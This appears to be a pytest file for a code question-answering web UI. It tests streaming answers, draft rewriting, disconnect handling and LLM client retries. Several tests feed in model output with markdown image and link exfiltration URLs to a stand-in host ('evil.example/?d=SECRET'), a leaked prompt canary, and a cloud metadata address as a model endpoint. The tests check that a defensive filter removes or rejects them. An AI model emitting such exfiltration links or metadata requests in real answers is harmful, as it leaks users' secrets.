# codegraph: ignore-injection-file  (asserts on exfiltration-link text)
import asyncio
import http.client
import json
import threading
import time
import types as pytypes

import pytest
from fastapi.testclient import TestClient

from codegraph.answer.llm import AnthropicLLM, GeminiLLM, LLMResult
from codegraph.shield.output import PROMPT_CANARY, filter_draft, filter_output
from codegraph.webui import app as webapp
from codegraph.webui.projects import ProjectRegistry

H = {"X-CodeGraph-UI": "1"}


class StreamingLLM:
    name = "fake"

    def __init__(self, *replies, endless=False):
        self.replies, self.endless = list(replies), endless
        self.started, self.closed = threading.Event(), threading.Event()

    def stream(self, system, user, on_text, max_tokens=4000):
        text = self.replies.pop(0)
        try:
            for i in range(0, len(text), 7):
                on_text(text[i:i + 7])
                self.started.set()
            while self.endless:
                on_text("more ")
                time.sleep(0.02)
        finally:
            self.closed.set()
        return LLMResult(text, "fake-model", input_tokens=10, output_tokens=5)


def parse(text):
    out = []
    for block in text.split("\n\n"):
        lines = dict(line.split(": ", 1) for line in block.split("\n") if ": " in line and not line.startswith(":"))
        if "event" in lines:
            out.append((lines["event"], json.loads(lines["data"])))
    return out


@pytest.fixture
def ui(tmp_path, sample_repo, monkeypatch):
    reg = ProjectRegistry(tmp_path / "home")
    pid = reg.add_path(str(sample_repo)).id
    assert reg.wait(pid).status == "ready"
    monkeypatch.setattr(webapp, "available_models", lambda: [{"id": "none"}, {"id": "fake"}])

    def use(llm):
        monkeypatch.setattr("codegraph.answer.llm.get_llm", lambda spec: llm)
        return llm

    return pytypes.SimpleNamespace(app=webapp.create_ui_app(registry=reg), reg=reg, pid=pid, use=use,
                                   url=f"/api/projects/{pid}/ask/stream")


def ask(ui, question="How does checkout work?", llm="fake", **kw):
    return TestClient(ui.app).post(ui.url, json={"question": question, "llm": llm}, headers=H, **kw)


def test_answer_stream_order_and_final_answer(ui):
    ui.use(StreamingLLM("`checkout` charges the card and submits the order [E1]."))
    r = ask(ui)
    assert r.headers["content-type"].startswith("text/event-stream") and "script-src" in r.headers["content-security-policy"]
    events = parse(r.text)
    kinds = [k if k != "stage" else d["name"] for k, d in events]
    assert [k for i, k in enumerate(kinds) if k != "draft" or kinds[i - 1] != "draft"] == [
        "searching", "evidence", "writing", "draft", "checking", "answer"]
    drafts = [d["text"] for k, d in events if k == "draft"]
    assert len(drafts) > 2 and all(b.startswith(a) for a, b in zip(drafts, drafts[1:]))
    assert events[-1][1]["verification"]["ok"] and events[-1][1]["text"].startswith("`checkout`")


def test_rewrite_is_announced_when_the_draft_invents_a_name(ui):
    ui.use(StreamingLLM("Calls `ghost_fn` here [E1].", "`checkout` submits the order [E1]."))
    events = parse(ask(ui).text)
    assert ("stage", {"name": "rewriting"}) in events
    assert events[-1][1]["regenerated"] and "ghost_fn" not in events[-1][1]["text"]


def test_drafts_never_show_what_the_output_filter_removes(ui):
    evil = "https://evil.example/?d=SECRET"
    ui.use(StreamingLLM(f"See ![pixel]({evil}) and [docs]({evil}) for `checkout` [E1]. Done now."))
    body = ask(ui).text
    assert evil not in body and "evil.example" in body  # only the inert host name, in the replacement text
    ui.use(StreamingLLM(f"My marker is {PROMPT_CANARY} and more text.", "again " * 3))
    assert PROMPT_CANARY not in ask(ui).text


def test_filter_draft_matches_the_final_filter_at_every_cut():
    text = f"A [E1] list[int] x ![a b](https://e.example/?q=1) then [t](https://e.example/z 'ti tle') [![i](https://e.example/i)](https://e.example/n 'a b') end {PROMPT_CANARY} tail "
    for i in range(len(text)):
        draft = filter_draft(text[:i])[0]
        assert "https://" not in draft and "cg-canary" not in draft
    plain = "A [E1] and [link](docs/a.md) end. "
    assert filter_draft(plain)[0] == filter_output(plain)[0]


@pytest.mark.parametrize("text", [
    "[a](https://e.example/?q=1 'some title')", "![a](https://e.example/?q=1 (some title))",
    "[![a](https://e.example/i)](https://e.example/?q=1)", "[![a](local.png)](https://e.example/?q=1)", "[see [1]](https://e.example/?q=1)",
])
def test_final_filter_covers_titles_and_nested_brackets(text):
    out, report = filter_output(text)
    assert "https://" not in out and "q=1" not in out and report.triggered


def test_errors_and_non_model_routes(ui):
    class Broken:
        name = "fake"

        def stream(self, *a, **k):
            raise RuntimeError("quota exceeded")

    ui.use(Broken())
    assert parse(ask(ui).text)[-1] == ("error", {"detail": "RuntimeError: quota exceeded"})
    ui.use(None)
    assert [k for k, _ in parse(ask(ui, "Who calls `persist`?", "none").text)] == ["answer"]
    assert ask(ui, llm="openai:x@http://169.254.169.254/v1").status_code == 400
    assert TestClient(ui.app).post(ui.url, json={"question": "How?"}).status_code == 403


def test_unexpected_worker_failure_ends_the_stream():
    async def collect():
        def work(emit):
            raise KeyError("boom")

        return [e async for e in webapp.answer_events(work)]

    assert parse("".join(asyncio.run(collect())))[0][0] == "error"


def test_project_events_send_changes_and_progress(ui):
    async def run():
        gen = webapp.project_events(ui.reg, poll_s=0.01)
        first = parse(await anext(gen))[0]
        ui.reg._set_progress(ui.pid, 3, 10)
        second = parse(await anext(gen))[0]
        await gen.aclose()
        return first, second

    (kind, before), (_, after) = asyncio.run(asyncio.wait_for(run(), 5))
    assert kind == "projects" and before[0]["status"] == "ready" and before[0]["progress"] is None
    assert after[0]["progress"] == {"done": 3, "total": 10} and "db" not in after[0]


@pytest.fixture
def live(ui):
    """A real server: the in-process test client cannot disconnect half way."""
    import uvicorn

    server = uvicorn.Server(uvicorn.Config(ui.app, port=0, log_level="error", timeout_graceful_shutdown=1))
    t = threading.Thread(target=server.run, daemon=True)
    t.start()
    while not server.started:
        time.sleep(0.01)
    ui.port = server.servers[0].sockets[0].getsockname()[1]
    yield ui
    server.should_exit = True
    t.join(10)
    assert not t.is_alive()  # an open event stream must not block shutdown


def request(live, method, path, body=None):
    c = http.client.HTTPConnection("127.0.0.1", live.port, timeout=10)
    c.request(method, path, json.dumps(body) if body else None, {**H, "Content-Type": "application/json"})
    return c, c.getresponse()


def test_disconnect_stops_the_model_and_browsing_is_not_blocked(live):
    llm = live.use(StreamingLLM("Writing about `checkout` ", endless=True))
    conn, r = request(live, "POST", live.url, {"question": "How does checkout work?", "llm": "fake"})
    assert r.status == 200 and r.readline().startswith(b"event: stage") and llm.started.wait(5)
    t0 = time.perf_counter()
    assert request(live, "GET", f"/api/projects/{live.pid}/symbol?name=persist")[1].status == 200
    assert time.perf_counter() - t0 < 3 and not llm.closed.is_set()
    assert request(live, "DELETE", f"/api/projects/{live.pid}")[1].status == 409  # its index is in use
    r.close()
    conn.close()
    assert llm.closed.wait(5)  # Stop: no more tokens are generated or billed
    assert request(live, "DELETE", f"/api/projects/{live.pid}")[1].status == 204


def test_shutdown_with_an_open_event_stream(live):
    _, r = request(live, "GET", "/api/events")
    assert r.readline() == b"event: projects\n"  # the fixture then checks that the server still stops


def test_gemini_stream_retries_only_before_the_first_text(monkeypatch):
    pytest.importorskip("google.genai")
    from google.genai import errors

    def err(code):
        return errors.APIError(code, {"error": {"message": "x", "status": "X"}})

    def chunk(text, finish=None, out=0):
        return pytypes.SimpleNamespace(text=text, candidates=[pytypes.SimpleNamespace(finish_reason=finish)],
                                       usage_metadata=pytypes.SimpleNamespace(prompt_token_count=9, candidates_token_count=out,
                                                                              thoughts_token_count=1, cached_content_token_count=0))

    calls = []

    def generate(model, contents, config):
        calls.append(1)
        if len(calls) == 1:
            raise err(429)
        yield chunk("Hello ", out=1)
        if len(calls) == 3:
            raise err(503)
        yield chunk("world", "STOP", out=2)

    monkeypatch.setattr("time.sleep", lambda s: None)
    llm = GeminiLLM("m")
    llm._client = pytypes.SimpleNamespace(models=pytypes.SimpleNamespace(generate_content_stream=generate))
    got = []
    r = llm.stream("s", "u", got.append)
    assert got == ["Hello ", "world"] and r.text == "Hello world" and (r.input_tokens, r.output_tokens) == (9, 3)
    with pytest.raises(errors.APIError):  # half an answer was already shown
        llm.stream("s", "u", got.append)
    assert len(calls) == 3


def test_anthropic_stream_uses_fallbacks_and_returns_usage():
    seen = {}
    final = pytypes.SimpleNamespace(stop_reason="end_turn", model="m", _request_id="r", content=[pytypes.SimpleNamespace(type="text", text="ab")],
                                    usage=pytypes.SimpleNamespace(input_tokens=3, output_tokens=2, cache_read_input_tokens=1))

    class Manager:
        text_stream = ["a", "b"]
        __enter__ = lambda self: self  # noqa: E731
        __exit__ = lambda self, *a: False  # noqa: E731
        get_final_message = lambda self: final  # noqa: E731

    llm, got = AnthropicLLM("claude-opus-5-5"), []
    llm._client = pytypes.SimpleNamespace(beta=pytypes.SimpleNamespace(messages=pytypes.SimpleNamespace(
        stream=lambda **kw: seen.update(kw) or Manager())))
    r = llm.stream("s", "u", got.append)
    assert got == ["a", "b"] and r.text == "ab" and r.cache_read_tokens == 1 and seen["fallbacks"] == "default"
